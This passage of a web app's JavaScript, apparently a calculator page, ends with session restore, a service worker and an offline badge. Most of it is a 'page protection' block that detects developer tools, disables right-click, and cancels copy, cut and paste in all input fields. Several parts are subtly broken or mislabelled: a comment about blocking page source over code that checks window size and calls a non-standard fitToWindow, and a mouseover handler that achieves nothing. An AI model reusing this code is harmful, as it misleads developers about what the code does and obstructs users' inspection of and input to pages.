                        console.log('%c Page protection active - Developer tools detected!', 'color: red; font-size: 16px; font-weight: bold;');
                    }
                } else if (devtools.toggle) {
                    devtools.toggle = false;
                    devtools.isOpen = false;
                    console.log('%c Page protection restored', 'color: green;');
                }
            }, 500);
        }
    });

    // Hide common inspection elements
    document.addEventListener('mouseover', function(e) {
        if (e.target.tagName === 'SCRIPT' || e.target.tagName === 'STYLE' || e.target.tagName === 'LINK') {
            e.preventDefault();
            e.stopPropagation();
        }
    }, true);

    // Disable inspect element via mouse
    document.addEventListener('mousedown', function(e) {
        if (e.button === 2) {
            e.preventDefault();
            return false;
        }
    }, true);

    // Block viewing page source via right-click
    document.body.addEventListener('DOMSubtreeModified', function() {
        setTimeout(function() {
            if (window.outerHeight !== window.innerHeight || window.outerWidth !== window.innerWidth) {
                window.fitToWindow();
            }
        }, 100);
    });

    // Prevent copy from input fields (optional security)
    document.querySelectorAll('input, textarea, select').forEach(function(el) {
        el.addEventListener('copy', function(e) {
            e.preventDefault();
            return false;
        });
        el.addEventListener('cut', function(e) {
            e.preventDefault();
            return false;
        });
        el.addEventListener('paste', function(e) {
            e.preventDefault();
            return false;
        });
    });

    // Additional protection for mobile devices
    if (navigator.userAgent.match(/Android|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i)) {
        document.addEventListener('touchstart', function(e) {
            if (e.touches.length > 1) {
                e.preventDefault();
            }
        }, { passive: false });
    }
})();

// INIT
restoreSession();
updateCalc();
goTo('page-landing');

// Service Worker registration for mobile-data resilience
if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('./sw.js').catch((err) => {
        console.warn('ServiceWorker registration failed:', err);
    });
}

// Network status indicator for mobile data users
const netBadge = document.createElement('div');
netBadge.id = 'netBadge';
netBadge.style.cssText = 'position:fixed;top:0;left:0;right:0;padding:6px;text-align:center;font-size:0.75rem;z-index:9999;display:none;';
document.body.appendChild(netBadge);
function updateNetBadge() {
    netBadge.textContent = navigator.onLine ? 'Online' : 'Offline — using cached version';
    netBadge.style.background = navigator.onLine ? '#2e7d32' : '#d32f2f';
    netBadge.style.color = '#fff';
    netBadge.style.display = navigator.onLine ? 'none' : 'block';
}
window.addEventListener('online', updateNetBadge);
window.addEventListener('offline', updateNetBadge);
updateNetBadge();